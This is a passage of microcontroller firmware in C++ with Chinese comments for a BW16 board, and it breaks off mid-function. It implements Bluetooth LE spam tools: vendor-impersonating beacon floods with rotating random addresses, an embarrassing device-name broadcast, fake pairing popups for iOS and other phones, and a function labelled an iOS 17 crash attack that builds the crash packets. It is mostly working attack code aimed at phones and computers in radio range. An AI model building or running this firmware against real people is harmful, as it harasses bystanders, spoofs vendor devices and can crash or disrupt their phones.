    drawBlePopupDisplay(title);
    lastDisplayUpdate = now;
  }
  
  return false; // Continue
}

// Common BLE popup rate control handler for delay loop
static bool handleBlePopupDelayLoop(const char* title, unsigned long& lastDisplayUpdate) {
  serviceWebDuringTask();
  if (g_taskStop) return true; // Web 请求停止
  if (g_displayReady && digitalRead(BTN_BACK) == LOW) return true; // Exit delay loop
  
  // Check for rate control during delay - 只在速率改变时刷新屏幕
  if (handleBlePopupRateControl()) {
    drawBlePopupDisplay(title);
    lastDisplayUpdate = millis();
  }
  
  return false; // Continue delay
}

// 蓝牙启动前回收内存并打印可用堆：
// BLE 协议栈初始化对内存敏感，内存不足时 GAP 无法进入 ready 状态。
static void bleLogFreeHeap(const char *stage) {
  scan_results.clear();
  scan_results.shrink_to_fit();
  Serial.print("[BLE] ");
  Serial.print(stage);
  Serial.print(" free heap: ");
  Serial.println((int)os_get_free_heap_size_arduino());
}

// BLE headset-like advertising test
void bleHeadsetTest() {
  // OLED UI: show status
  display.clearDisplay();
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  oledDrawCenteredLine("[蓝牙信标发送]", 25);
  oledDrawCenteredLine("按BACK退出", 50);
  display.display();

  // 标记BLE资源开始使用
  g_bleResourcesInUse = true;
  g_bleActiveAdvertising = false; // 初始状态
  g_lastBleActivity = millis();

  // Initialize BLE and configure non-connectable advertising
  bleLogFreeHeap("before init");
  BLE.init();
  BLE.setDeviceName("按摩震动棒");
  BLE.setDeviceAppearance(GAP_GATT_APPEARANCE_HUMAN_INTERFACE_DEVICE);

  BLE.configAdvert()->setAdvType(GAP_ADTYPE_ADV_NONCONN_IND);
  BLE.configAdvert()->setMinInterval(80);  // 50ms
  BLE.configAdvert()->setMaxInterval(160); // 100ms

  // Start peripheral mode (advertising only, non-connectable)
  BLE.beginPeripheral();

  // Generate a pool of STATIC random addresses (减少内存使用)
  const uint8_t maxClones = 20; // 从10减少到20以节省内存
  static uint8_t addrPool[maxClones][6];
  for (uint8_t i = 0; i < maxClones; i++) {
    if (le_gen_rand_addr(GAP_RAND_ADDR_STATIC, addrPool[i]) != GAP_CAUSE_SUCCESS) {
      le_gen_rand_addr(GAP_RAND_ADDR_NON_RESOLVABLE, addrPool[i]);
    }
  }
  // Ensure advertising uses RANDOM local address type
  uint8_t local_bd_type = GAP_LOCAL_ADDR_LE_RANDOM;
  le_adv_set_param(GAP_PARAM_ADV_LOCAL_ADDR_TYPE, sizeof(local_bd_type), &local_bd_type);

  const uint16_t perCloneMs = 80; // 减少切换延时，提高切换速度
  uint8_t idx = 0;

  while (!g_taskStop) {
    serviceWebDuringTask();
    if (g_displayReady && digitalRead(BTN_BACK) == LOW) { delay(200); break; }

    // Stop current advertising to switch address and name
    BLE.configAdvert()->stopAdv();

    // Set next address from pool
    le_set_rand_addr(addrPool[idx]);
    delay(20);

    // Build advert payloads
    BLEAdvertData cadv; BLEAdvertData cscn;
    cadv.addFlags(GAP_ADTYPE_FLAGS_LIMITED | GAP_ADTYPE_FLAGS_BREDR_NOT_SUPPORTED);
    char namebuf[24];
    snprintf(namebuf, sizeof(namebuf), "按摩震动棒");
    cadv.addCompleteName(namebuf);
    cadv.addAppearance(GAP_GATT_APPEARANCE_HUMAN_INTERFACE_DEVICE);
    cadv.addCompleteServices(BLEUUID("1812"));
    uint8_t mfg[8]; uint16_t company = 0xFFFF;
    mfg[0] = 7; mfg[1] = 0xFF; mfg[2] = (uint8_t)(company & 0xFF); mfg[3] = (uint8_t)(company >> 8);
    mfg[4] = idx; mfg[5] = addrPool[idx][3]; mfg[6] = addrPool[idx][4]; mfg[7] = addrPool[idx][5];
    cadv.addData(mfg, sizeof(mfg));
    cscn.addAppearance(GAP_GATT_APPEARANCE_HUMAN_INTERFACE_DEVICE);
    BLE.configAdvert()->setAdvData(cadv);
    BLE.configAdvert()->setScanRspData(cscn);
    BLE.configAdvert()->updateAdvertParams();

    // Restart advertising
    BLE.configAdvert()->startAdv();

    unsigned long start = millis();
    while (millis() - start < perCloneMs) {
      serviceWebDuringTask();
      if (g_taskStop) break;
      if (g_displayReady && digitalRead(BTN_BACK) == LOW) break;
      delay(10);
    }
    idx = (uint8_t)((idx + 1) % maxClones);
  }

  // Stop BLE and clean up resources
  Serial.println("停止BLE广播并清理资源...");
  BLE.configAdvert()->stopAdv();
  g_bleActiveAdvertising = false;
  delay(100);
  // 保留 BT 协议栈：AmebaD 上 deinit 后再次初始化会卡在 GAP 未就绪
  g_bleResourcesInUse = false;
  g_lastBleActivity = millis();
  Serial.println("BLE资源清理完成");
}

// ===== Generic BLE Menu System Implementation =====
void showGenericBleMenu(const char* /* title */, const BleMenuItem* items, int itemCount) {
  static int g_genericBleState = 0;
  static int g_genericBleStartIndex = 0;
  
  const int ITEM_H = 16;
  const int Y_OFF = 2;
  const int MAX_DISPLAY_ITEMS = 4;
  
  // 重置选择状态
  g_genericBleState = 0;
  g_genericBleStartIndex = 0;
  
  unsigned long lastUpTime = 0, lastDownTime = 0, lastOkTime = 0, lastBackTime = 0;
  
  while (true) {
    unsigned long now = millis();
    
    // 处理BACK按键
    if (digitalRead(BTN_BACK) == LOW) {
      if (now - lastBackTime > DEBOUNCE_DELAY) {
        lastBackTime = now;
        // 等待按键释放，避免主循环立即检测到返回键
        while(digitalRead(BTN_BACK) == LOW) { delay(10); }
        return;
      }
    }
    
    // 处理OK按键
    if (digitalRead(BTN_OK) == LOW) {
      if (now - lastOkTime > DEBOUNCE_DELAY) {
        lastOkTime = now;
        stabilizeButtonState();
        
        int selIndex = g_genericBleStartIndex + g_genericBleState;
        if (selIndex >= 0 && selIndex < itemCount && items[selIndex].action) {
          items[selIndex].action();
        }
        // 不要return，继续菜单循环
      }
    }
    
    // 处理UP按键
    if (digitalRead(BTN_UP) == LOW) {
      if (now - lastUpTime > DEBOUNCE_DELAY) {
        if (g_genericBleState > 0) {
          int yFrom = Y_OFF + g_genericBleState * ITEM_H;
          g_genericBleState--;
          int yTo = Y_OFF + g_genericBleState * ITEM_H;
          animateGenericBleMenu(yFrom, yTo, 14, items, itemCount, g_genericBleStartIndex);
        } else if (g_genericBleStartIndex > 0) {
          g_genericBleStartIndex--;
          int yFrom = Y_OFF + 1 * ITEM_H;
          int yTo = Y_OFF + 0 * ITEM_H;
          g_genericBleState = 0;
          animateGenericBleMenu(yFrom, yTo, 14, items, itemCount, g_genericBleStartIndex);
        }
        lastUpTime = now;
      }
    }
    
    // 处理DOWN按键
    if (digitalRead(BTN_DOWN) == LOW) {
      if (now - lastDownTime > DEBOUNCE_DELAY) {
        if (g_genericBleState < MAX_DISPLAY_ITEMS - 1 && (g_genericBleStartIndex + g_genericBleState) < itemCount - 1) {
          int yFrom = Y_OFF + g_genericBleState * ITEM_H;
          g_genericBleState++;
          int yTo = Y_OFF + g_genericBleState * ITEM_H;
          animateGenericBleMenu(yFrom, yTo, 14, items, itemCount, g_genericBleStartIndex);
        } else if ((g_genericBleStartIndex + MAX_DISPLAY_ITEMS) < itemCount) {
          g_genericBleStartIndex++;
          int yFrom = Y_OFF + (MAX_DISPLAY_ITEMS - 2) * ITEM_H;
          int yTo = Y_OFF + (MAX_DISPLAY_ITEMS - 1) * ITEM_H;
          g_genericBleState = MAX_DISPLAY_ITEMS - 1;
          animateGenericBleMenu(yFrom, yTo, 14, items, itemCount, g_genericBleStartIndex);
        }
        lastDownTime = now;
      }
    }
    
    // 主绘制循环 - 完全按照原始代码的方式
    display.clearDisplay();
    drawGenericBleMenuBase(items, itemCount, g_genericBleStartIndex);
    int rectY = Y_OFF + g_genericBleState * ITEM_H;
    display.drawRoundRect(0, rectY - 2, display.width(), 14, 2, SSD1306_WHITE);
    display.display();
    delay(40);
  }
}

static void drawGenericBleMenuBase(const BleMenuItem* items, int itemCount, int startIndex) {
  display.clearDisplay();
  const int ITEM_H = 16;
  const int Y_OFF = 2;
  const int MAX_DISPLAY_ITEMS = 4;
  
  // 完全按照原始蓝牙弹窗菜单的方式绘制
  for (int i = 0; i < MAX_DISPLAY_ITEMS && (startIndex + i) < itemCount; i++) {
    int yPos = Y_OFF + i * ITEM_H;
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    u8g2_for_adafruit_gfx.setCursor(5, yPos + 10);
    u8g2_for_adafruit_gfx.print(items[startIndex + i].label);
    drawRightChevron(yPos - 2, 14, false);
  }
}

static void animateGenericBleMenu(int yFrom, int yTo, int rectHeight, const BleMenuItem* items, int itemCount, int startIndex) {
  // 完全按照原始动画代码
  const int delayPerStepMs = SELECT_MOVE_TOTAL_MS / ANIM_STEPS;
  const int width = display.width();
  unsigned long nextStepDeadline = millis() + delayPerStepMs;
  
  for (int s = 1; s <= ANIM_STEPS; s++) {
    int y = yFrom + ((yTo - yFrom) * s) / ANIM_STEPS;
    drawGenericBleMenuBase(items, itemCount, startIndex);
    display.drawRoundRect(0, y, width, rectHeight, 2, SSD1306_WHITE);
    if ((s % DISPLAY_FLUSH_EVERY_FRAMES) == 0 || s == ANIM_STEPS) display.display();
    while ((long)(millis() - nextStepDeadline) < 0) { }
    nextStepDeadline += delayPerStepMs;
  }
}

// ===== Enhanced BLE Beacon Device Menu =====

void bleBeaconDeviceMenu() {
  // 定义信标设备菜单项
  static const BleMenuItem beaconMenuItems[] = {
    {"广播:Apple全家桶", bleBeaconAppleAction},
    {"广播:小米全家桶", bleBeaconXiaomiAction},
    {"广播:华为全家桶", bleBeaconHuaweiAction},
    {"广播:Google全家桶", bleBeaconGoogleAction},
    {"广播:米家大杂烩", bleBeaconMixedAction},
    {"广播:罕见设备", bleBeaconMiscAction},
    {"广播:儿童玩具", bleBeaconToyAction}
  };
  static const int beaconMenuCount = sizeof(beaconMenuItems) / sizeof(beaconMenuItems[0]);
  
  showGenericBleMenu("", beaconMenuItems, beaconMenuCount);
}

// BLE信标设备类别回调函数实现
void bleBeaconAppleAction() {
  if (showConfirmModal("启动Apple设备广播")) {
    bleBeaconBroadcast(BLE_CATEGORY_APPLE);
  }
}

void bleBeaconXiaomiAction() {
  if (showConfirmModal("启动小米设备广播")) {
    bleBeaconBroadcast(BLE_CATEGORY_XIAOMI);
  }
}

void bleBeaconToyAction() {
  if (showConfirmModal("启动玩具设备广播")) {
    bleBeaconBroadcast(BLE_CATEGORY_TOY);
  }
}

void bleBeaconHuaweiAction() {
  if (showConfirmModal("启动华为设备广播")) {
    bleBeaconBroadcast(BLE_CATEGORY_HUAWEI);
  }
}

void bleBeaconGoogleAction() {
  if (showConfirmModal("启动Google设备广播")) {
    bleBeaconBroadcast(BLE_CATEGORY_GOOGLE);
  }
}

void bleBeaconMiscAction() {
  if (showConfirmModal("启动罕见设备广播")) {
    bleBeaconBroadcast(BLE_CATEGORY_MISC);
  }
}

void bleBeaconMixedAction() {
  if (showConfirmModal("启动米家大杂烩广播")) {
    bleBeaconBroadcast(BLE_CATEGORY_MIXED);
  }
}

// ===== Enhanced BLE Beacon Broadcast Function =====
void bleBeaconBroadcast(BleDeviceCategory category) {
  const BleBeaconDevice* devices = nullptr;
  int deviceCount = 0;
  const char* categoryName = "";
  
  // 根据类别选择设备数组
  switch (category) {
    case BLE_CATEGORY_APPLE:
      devices = g_appleDevices;
      deviceCount = g_appleDeviceCount;
      categoryName = "Apple全家桶";
      break;
    case BLE_CATEGORY_XIAOMI:
      devices = g_xiaomiDevices;
      deviceCount = g_xiaomiDeviceCount;
      categoryName = "小米全家桶";
      break;
    case BLE_CATEGORY_TOY:
      devices = g_toyDevices;
      deviceCount = g_toyDeviceCount;
      categoryName = "儿童玩具";
      break;
    case BLE_CATEGORY_HUAWEI:
      devices = g_huaweiDevices;
      deviceCount = g_huaweiDeviceCount;
      categoryName = "华为全家桶";
      break;
    case BLE_CATEGORY_GOOGLE:
      devices = g_googleDevices;
      deviceCount = g_googleDeviceCount;
      categoryName = "Google全家桶";
      break;
    case BLE_CATEGORY_MIXED:
      devices = g_mixedDevices;
      deviceCount = g_mixedDeviceCount;
      categoryName = "米家大杂烩";
      break;
    case BLE_CATEGORY_MISC:
      devices = g_miscDevices;
      deviceCount = g_miscDeviceCount;
      categoryName = "罕见设备";
      break;
    default:
      return;
  }
  
  // OLED UI: 显示状态
  display.clearDisplay();
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  oledDrawCenteredLine("[蓝牙信标发送]", 12);
  
  char statusBuf[32];
  snprintf(statusBuf, sizeof(statusBuf), "广播: %s", categoryName);
  oledDrawCenteredLine(statusBuf, 26);
  oledDrawCenteredLine("按BACK退出", 60);
  display.display();

  // 标记BLE资源开始使用
  g_bleResourcesInUse = true;
  g_bleActiveAdvertising = false; // 初始状态
  g_lastBleActivity = millis();

  // 初始化BLE并配置非连接广播 - 优化广播频率
  bleLogFreeHeap("before init");
  BLE.init();
  BLE.setDeviceName("BW16-BLE");
  BLE.setDeviceAppearance(GAP_GATT_APPEARANCE_GENERIC_COMPUTER);

  BLE.configAdvert()->setAdvType(GAP_ADTYPE_ADV_NONCONN_IND);
  BLE.configAdvert()->setMinInterval(20);  // 优化：从50ms减少到20ms
  BLE.configAdvert()->setMaxInterval(40);  // 优化：从120ms减少到40ms

  // 启动外围模式（仅广播，不可连接）
  BLE.beginPeripheral();

  // 生成静态随机地址池 - 增加地址数量提高多样性
  const uint8_t maxClones = 32; // 优化：从32增加到64
  static uint8_t addrPool[maxClones][6];
  for (uint8_t i = 0; i < maxClones; i++) {
    if (le_gen_rand_addr(GAP_RAND_ADDR_STATIC, addrPool[i]) != GAP_CAUSE_SUCCESS) {
      le_gen_rand_addr(GAP_RAND_ADDR_NON_RESOLVABLE, addrPool[i]);
    }
  }
  
  // 确保广播使用随机本地地址类型
  uint8_t local_bd_type = GAP_LOCAL_ADDR_LE_RANDOM;
  le_adv_set_param(GAP_PARAM_ADV_LOCAL_ADDR_TYPE, sizeof(local_bd_type), &local_bd_type);

  // 优化：减少切换延时，提高切换速度
  const uint16_t perCloneMs = 50; // 优化：从100ms减少到50ms
  uint8_t addrIdx = 0;
  
  // 优化：创建设备索引数组，实现真正的随机化避免连续相同设备
  static int deviceIndices[64]; // 增加数组大小支持更多设备
  int maxDeviceIndices = std::min(64, deviceCount * 8); // 每个设备重复8次，增加多样性
  
  // 初始化设备索引数组，确保每个设备都有足够的重复
  for (int i = 0; i < maxDeviceIndices; i++) {
    deviceIndices[i] = i % deviceCount;
  }
  
  // 使用改进的Fisher-Yates洗牌算法，确保真正的随机分布
  for (int i = maxDeviceIndices - 1; i > 0; i--) {
    int j = random(0, i + 1);
    int temp = deviceIndices[i];
    deviceIndices[i] = deviceIndices[j];
    deviceIndices[j] = temp;
  }
  
  // 额外验证：确保相邻设备不重复
  for (int i = 1; i < maxDeviceIndices; i++) {
    if (deviceIndices[i] == deviceIndices[i-1]) {
      // 如果发现重复，与后面的设备交换
      for (int j = i + 1; j < maxDeviceIndices; j++) {
        if (deviceIndices[j] != deviceIndices[i-1]) {
          int temp = deviceIndices[i];
          deviceIndices[i] = deviceIndices[j];
          deviceIndices[j] = temp;
          break;
        }
      }
    }
  }
  
  int deviceArrayIdx = 0;
  
  unsigned long lastDisplayUpdate = 0;
  const unsigned long displayUpdateInterval = 300; // 优化：减少显示更新间隔

  while (!g_taskStop) {
    serviceWebDuringTask();
    if (g_displayReady && digitalRead(BTN_BACK) == LOW) { 
      delay(200); 
      break; 
    }

    // 停止当前广播以切换地址和设备信息
    BLE.configAdvert()->stopAdv();

    // 从池中设置下一个地址
    le_set_rand_addr(addrPool[addrIdx]);
    delay(5); // 优化：从20ms减少到5ms

    // 构建广播载荷
    BLEAdvertData cadv;
    BLEAdvertData cscn;
    
    // 优化：使用智能设备选择算法，避免连续相同设备
    int deviceIdx = deviceIndices[deviceArrayIdx];
    
    // 额外检查：如果当前设备与前一个相同，尝试选择不同的设备
    static int lastDeviceIdx = -1;
    if (deviceIdx == lastDeviceIdx && deviceCount > 1) {
      // 尝试从当前索引开始找到下一个不同的设备
      for (int i = 1; i < maxDeviceIndices; i++) {
        int nextIdx = (deviceArrayIdx + i) % maxDeviceIndices;
        if (deviceIndices[nextIdx] != lastDeviceIdx) {
          deviceIdx = deviceIndices[nextIdx];
          deviceArrayIdx = nextIdx; // 更新索引位置
          break;
        }
      }
    }
    lastDeviceIdx = deviceIdx;
    
    const BleBeaconDevice& currentDevice = devices[deviceIdx];
    
    cadv.addFlags(GAP_ADTYPE_FLAGS_LIMITED | GAP_ADTYPE_FLAGS_BREDR_NOT_SUPPORTED);
    
    // 添加设备名称（完整名称，必要时通过调整附加字段确保包长）
    char namebuf[32];
    snprintf(namebuf, sizeof(namebuf), "%s", currentDevice.name);
    
    cadv.addCompleteName(namebuf);
    cadv.addAppearance(currentDevice.appearance);
    // 为保证名称不被截断，优先移除可选字段以控制包大小
    // 仅当名称较长时才添加完整服务UUID到扫描响应包
    cscn.addCompleteServices(BLEUUID(currentDevice.service_uuid));
    
    // 将制造商数据移动到扫描响应，避免挤占广播包导致名称截断
    uint8_t mfg[8];
    mfg[0] = 7;
    mfg[1] = 0xFF;
    mfg[2] = (uint8_t)(currentDevice.company_id & 0xFF);
    mfg[3] = (uint8_t)(currentDevice.company_id >> 8);
    mfg[4] = deviceIdx;
    mfg[5] = addrPool[addrIdx][3];
    mfg[6] = addrPool[addrIdx][4];
    mfg[7] = addrPool[addrIdx][5];
    cscn.addData(mfg, sizeof(mfg));
    
    cscn.addAppearance(currentDevice.appearance);
    
    BLE.configAdvert()->setAdvData(cadv);
    BLE.configAdvert()->setScanRspData(cscn);
    BLE.configAdvert()->updateAdvertParams();

    // 重新启动广播
    BLE.configAdvert()->startAdv();
    
    // 更新显示（定期仅刷新设备名称区域，避免其他文字闪烁）
    unsigned long now = millis();
    if (now - lastDisplayUpdate >= displayUpdateInterval) {
      u8g2_for_adafruit_gfx.setFontMode(1);
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
      // 清除名称行所在区域再绘制（不清整屏），扩大清除高度防止重叠
      display.fillRect(0, 32, display.width(), 20, SSD1306_BLACK);
      oledDrawCenteredLine(namebuf, 44);
      display.display();
      lastDisplayUpdate = now;
    }

    // 等待指定时间
    unsigned long start = millis();
    while (millis() - start < perCloneMs) { 
      serviceWebDuringTask();
      if (g_taskStop) break;
      if (g_displayReady && digitalRead(BTN_BACK) == LOW) break; 
      delay(5); // 优化：从10ms减少到5ms
    }
    
    // 切换到下一个地址和设备
    addrIdx = (uint8_t)((addrIdx + 1) % maxClones);
    deviceArrayIdx = (deviceArrayIdx + 1) % maxDeviceIndices;
    
    // 优化：每轮结束后重新随机化设备顺序，使用改进的算法
    if (deviceArrayIdx == 0) {
      // 使用改进的Fisher-Yates洗牌算法
      for (int i = maxDeviceIndices - 1; i > 0; i--) {
        int j = random(0, i + 1);
        int temp = deviceIndices[i];
        deviceIndices[i] = deviceIndices[j];
        deviceIndices[j] = temp;
      }
      
      // 额外验证：确保相邻设备不重复
      for (int i = 1; i < maxDeviceIndices; i++) {
        if (deviceIndices[i] == deviceIndices[i-1]) {
          // 如果发现重复，与后面的设备交换
          for (int j = i + 1; j < maxDeviceIndices; j++) {
            if (deviceIndices[j] != deviceIndices[i-1]) {
              int temp = deviceIndices[i];
              deviceIndices[i] = deviceIndices[j];
              deviceIndices[j] = temp;
              break;
            }
          }
        }
      }
    }
  }

  // 停止BLE并清理资源
  Serial.println("停止BLE广播并清理资源...");
  BLE.configAdvert()->stopAdv();
  g_bleActiveAdvertising = false;
  delay(100);
  // 保留 BT 协议栈：AmebaD 上 deinit 后再次初始化会卡在 GAP 未就绪
  g_bleResourcesInUse = false;
  g_lastBleActivity = millis();
  Serial.println("BLE资源清理完成");
}

// Common BLE init helper - 优化广播频率
static void bleEnsureInitAndParams() {
  // 标记BLE资源开始使用
  g_bleResourcesInUse = true;
  g_bleActiveAdvertising = false; // 初始状态
  g_lastBleActivity = millis();
  
  bleLogFreeHeap("before init");
  BLE.init();
  BLE.setDeviceName("BW16-BLE");
  BLE.configAdvert()->setAdvType(GAP_ADTYPE_ADV_NONCONN_IND);
  BLE.configAdvert()->setMinInterval(20);  // 优化：从40ms减少到20ms
  BLE.configAdvert()->setMaxInterval(40);  // 优化：从60ms减少到40ms
  BLE.beginPeripheral();
  uint8_t local_bd_type = GAP_LOCAL_ADDR_LE_RANDOM;
  le_adv_set_param(GAP_PARAM_ADV_LOCAL_ADDR_TYPE, sizeof(local_bd_type), &local_bd_type);
}

void blePopupMenu() {
  // 定义弹窗功能菜单项
  static const BleMenuItem popupMenuItems[] = {
    {"iOS 设备配对弹窗", blePopupStart_iOS},
    {"iOS Action Modal", blePopupStart_iOSActionModal},
    {"iOS 17 崩溃攻击", blePopupStart_iOS17Crash},
    {"Windows Swift Pair", blePopupStart_WindowsSwiftPair},
    {"三星EasySetup", blePopupStart_SamsungEasySetup},
    {"↓部分设备有效↓", blePopupShowFastPairInfo},
    {"Google快速配对", blePopupStart_AndroidFastPair},
    {"小米/红米快速配对", blePopupStart_XiaomiFastPair},
    {"一加快速配对", blePopupStart_OnePlusFastPair},
    {"华为快速配对", blePopupStart_HuaweiFastPair},
    {"OPPO快速配对", blePopupStart_OppoFastPair},
    {"realme快速配对", blePopupStart_RealmeFastPair}
  };
  static const int popupMenuCount = sizeof(popupMenuItems) / sizeof(popupMenuItems[0]);
  
  showGenericBleMenu("", popupMenuItems, popupMenuCount);
}

// iOS popup
// Apple Proximity Pair devices (from fl-BLE_SPAM)
void blePopupStart_iOS() {
  const char* title = "[iOS 设备配对弹窗]";
  drawBlePopupDisplay(title);

  bleEnsureInitAndParams();

  // Apple device models for Proximity Pair
  const uint16_t appleModels[] = {
    0x0E20, // AirPods Pro
    0x0620, // Beats Solo 3
    0x0A20, // AirPods Max
    0x1020, // Beats Flex
    0x0055, // Airtag
    0x0030, // Hermes Airtag
    0x0220, // AirPods
    0x0F20, // AirPods 2nd Gen
    0x1320, // AirPods 3rd Gen
    0x1420, // AirPods Pro 2nd Gen
    0x0320, // Powerbeats 3
    0x0B20, // Powerbeats Pro
    0x0C20, // Beats Solo Pro
    0x1120, // Beats Studio Buds
    0x0520, // Beats X
    0x0920, // Beats Studio 3
    0x1720, // Beats Studio Pro
    0x1220, // Beats Fit Pro
    0x1620, // Beats Studio Buds+
  };
  const size_t modelCount = sizeof(appleModels) / sizeof(appleModels[0]);

  const uint8_t maxClones = 24; // 优化：从12增加到24提高多样性
  static uint8_t addrPool[maxClones][6];
  for (uint8_t i = 0; i < maxClones; i++) {
    if (le_gen_rand_addr(GAP_RAND_ADDR_STATIC, addrPool[i]) != GAP_CAUSE_SUCCESS) {
      le_gen_rand_addr(GAP_RAND_ADDR_NON_RESOLVABLE, addrPool[i]);
    }
  }

  uint8_t idx = 0;
  unsigned long lastDisplayUpdate = 0;
  
  while (true) {
    if (handleBlePopupMainLoop(title, lastDisplayUpdate)) break;

    BLE.configAdvert()->stopAdv();
    le_set_rand_addr(addrPool[idx]);
    delay(2); // 优化：减少切换延时

    // Build Apple Continuity Proximity Pair packet
    uint16_t model = appleModels[random(0, modelCount)];
    uint8_t prefix = (model == 0x0055 || model == 0x0030) ? 0x05 : 0x01;
    
    uint8_t packet[31];
    uint8_t i = 0;
    
    packet[i++] = 30; // Size
    packet[i++] = 0xFF; // AD Type (Manufacturer Specific)
    packet[i++] = 0x4C; // Company ID (Apple, Inc.)
    packet[i++] = 0x00; // ...
    packet[i++] = 0x07; // Continuity Type (Proximity Pair)
    packet[i++] = 25; // Continuity Size
    packet[i++] = prefix; // Prefix (paired 0x01 new 0x07 airtag 0x05)
    packet[i++] = (model >> 8) & 0xFF; // Model high byte
    packet[i++] = model & 0xFF; // Model low byte
    packet[i++] = 0x55; // Status
    packet[i++] = ((random(0, 10) << 4) + random(0, 10)); // Buds Battery Level
    packet[i++] = ((random(0, 8) << 4) + random(0, 10)); // Charging Status and Battery Case Level
    packet[i++] = random(0, 256); // Lid Open Counter
    packet[i++] = 0x00; // Device Color
    packet[i++] = 0x00;
    // Encrypted Payload (16 bytes random)
    for (int j = 0; j < 16; j++) {
      packet[i++] = random(0, 256);
    }

    BLEAdvertData adv;
    adv.addData(packet, 31);
    BLE.configAdvert()->setAdvData(adv);
    BLE.configAdvert()->setScanRspData(adv);
    BLE.configAdvert()->updateAdvertParams();
    BLE.configAdvert()->startAdv();

    unsigned long start = millis();
    unsigned long currentDelay = std::max(20UL, (unsigned long)getBlePopupDelay() / 2); // 优化：减少延迟时间
    while (millis() - start < currentDelay) { 
      if (handleBlePopupDelayLoop(title, lastDisplayUpdate)) break;
      delay(5); // 优化：从10ms减少到5ms
    }
    idx = (uint8_t)((idx + 1) % maxClones);
  }
  performCompleteBleCleanup();
}

// iOS Action Modal (from fl-BLE_SPAM)
void blePopupStart_iOSActionModal() {
  const char* title = "[iOS Action Modal]";
  drawBlePopupDisplay(title);

  bleEnsureInitAndParams();

  // Action types from fl-BLE_SPAM
  const uint8_t actions[] = {
    0x13, // AppleTV AutoFill
    0x27, // AppleTV Connecting...
    0x20, // Join This AppleTV?
    0x19, // AppleTV Audio Sync
    0x1E, // AppleTV Color Balance
    0x09, // Setup New iPhone
    0x02, // Transfer Phone Number
    0x0B, // HomePod Setup
    0x01, // Setup New AppleTV
    0x06, // Pair AppleTV
    0x0D, // HomeKit AppleTV Setup
    0x2B, // AppleID for AppleTV?
  };
  const size_t actionCount = sizeof(actions) / sizeof(actions[0]);

  unsigned long lastDisplayUpdate = 0;
  
  while (true) {
    if (handleBlePopupMainLoop(title, lastDisplayUpdate)) break;

    BLE.configAdvert()->stopAdv();
    uint8_t rnd[6]; 
    le_gen_rand_addr(GAP_RAND_ADDR_NON_RESOLVABLE, rnd); 
    le_set_rand_addr(rnd);

    // Build Apple Continuity Nearby Action packet
    uint8_t action = actions[random(0, actionCount)];
    uint8_t flag = 0xC0;
    
    // Special flag handling from fl-BLE_SPAM
    if (action == 0x20 && random(0, 2)) flag--; // More spam for 'Join This AppleTV?'
    if (action == 0x09 && random(0, 2)) flag = 0x40; // Glitched 'Setup New Device'
    
    uint8_t packet[11];
    uint8_t i = 0;
    
    packet[i++] = 10; // Size
    packet[i++] = 0xFF; // AD Type (Manufacturer Specific)
    packet[i++] = 0x4C; // Company ID (Apple, Inc.)
    packet[i++] = 0x00; // ...
    packet[i++] = 0x0F; // Continuity Type (Nearby Action)
    packet[i++] = 5; // Continuity Size
    packet[i++] = flag; // Action Flags
    packet[i++] = action; // Action Type
    // Authentication Tag (3 bytes random)
    packet[i++] = random(0, 256);
    packet[i++] = random(0, 256);
    packet[i++] = random(0, 256);

    BLEAdvertData adv;
    adv.addData(packet, 11);
    BLE.configAdvert()->setAdvData(adv);
    BLE.configAdvert()->setScanRspData(adv);
    BLE.configAdvert()->updateAdvertParams();
    BLE.configAdvert()->startAdv();

    unsigned long start = millis();
    unsigned long currentDelay = std::max(20UL, (unsigned long)getBlePopupDelay() / 2); // 优化：减少延迟时间
    while (millis() - start < currentDelay) { 
      if (handleBlePopupDelayLoop(title, lastDisplayUpdate)) break;
      delay(5); // 优化：从10ms减少到5ms
    }
  }
  performCompleteBleCleanup();
}

// iOS 17 Crash (from fl-BLE_SPAM)
void blePopupStart_iOS17Crash() {
  const char* title = "[iOS 17 崩溃攻击]";
  drawBlePopupDisplay(title);

  bleEnsureInitAndParams();

  // Action types for crash payload
  const uint8_t actions[] = {
    0x13, // AppleTV AutoFill
    0x27, // AppleTV Connecting...
    0x20, // Join This AppleTV?
    0x19, // AppleTV Audio Sync
    0x1E, // AppleTV Color Balance
    0x09, // Setup New iPhone
    0x02, // Transfer Phone Number
    0x0B, // HomePod Setup
    0x01, // Setup New AppleTV
    0x06, // Pair AppleTV
    0x0D, // HomeKit AppleTV Setup
    0x2B, // AppleID for AppleTV?
  };
  const size_t actionCount = sizeof(actions) / sizeof(actions[0]);

  unsigned long lastDisplayUpdate = 0;
  
  while (true) {
    if (handleBlePopupMainLoop(title, lastDisplayUpdate)) break;

    BLE.configAdvert()->stopAdv();
    uint8_t rnd[6]; 
    le_gen_rand_addr(GAP_RAND_ADDR_NON_RESOLVABLE, rnd); 
    le_set_rand_addr(rnd);

    // Build iOS 17 crash packet (Custom Crash from fl-BLE_SPAM)
    uint8_t action = actions[random(0, actionCount)];
    uint8_t flag = 0xC0;
    
    if (action == 0x20 && random(0, 2)) flag--; // More spam for 'Join This AppleTV?'
    if (action == 0x09 && random(0, 2)) flag = 0x40; // Glitched 'Setup New Device'
    
    uint8_t packet[17];
    uint8_t i = 0;
    
    packet[i++] = 16; // Size
    packet[i++] = 0xFF; // AD Type (Manufacturer Specific)
    packet[i++] = 0x4C; // Company ID (Apple, Inc.)
    packet[i++] = 0x00; // ...
    packet[i++] = 0x0F; // Continuity Type (Nearby Action)
    packet[i++] = 0x05; // Continuity Size
    packet[i++] = flag; // Action Flags
    packet[i++] = action; // Action Type
    // Authentication Tag (3 bytes random)
    packet[i++] = random(0, 256);
    packet[i++] = random(0, 256);
    packet[i++] = random(0, 256);
    
    packet[i++] = 0x00; // Terminator (?)
    packet[i++] = 0x00; // ...
    
    packet[i++] = 0x10; // Continuity Type (Nearby Info)
    // Shenanigans (3 bytes random)
    packet[i++] = random(0, 256);
    packet[i++] = random(0, 256);
    packet[i++] = random(0, 256);

    BLEAdvertData adv;
    adv.addData(packet, 17);
    BLE.configAdvert()->setAdvData(adv);
    BLE.configAdvert()->setScanRspData(adv);
    BLE.configAdvert()->updateAdvertParams();
    BLE.configAdvert()->startAdv();

    unsigned long start = millis();
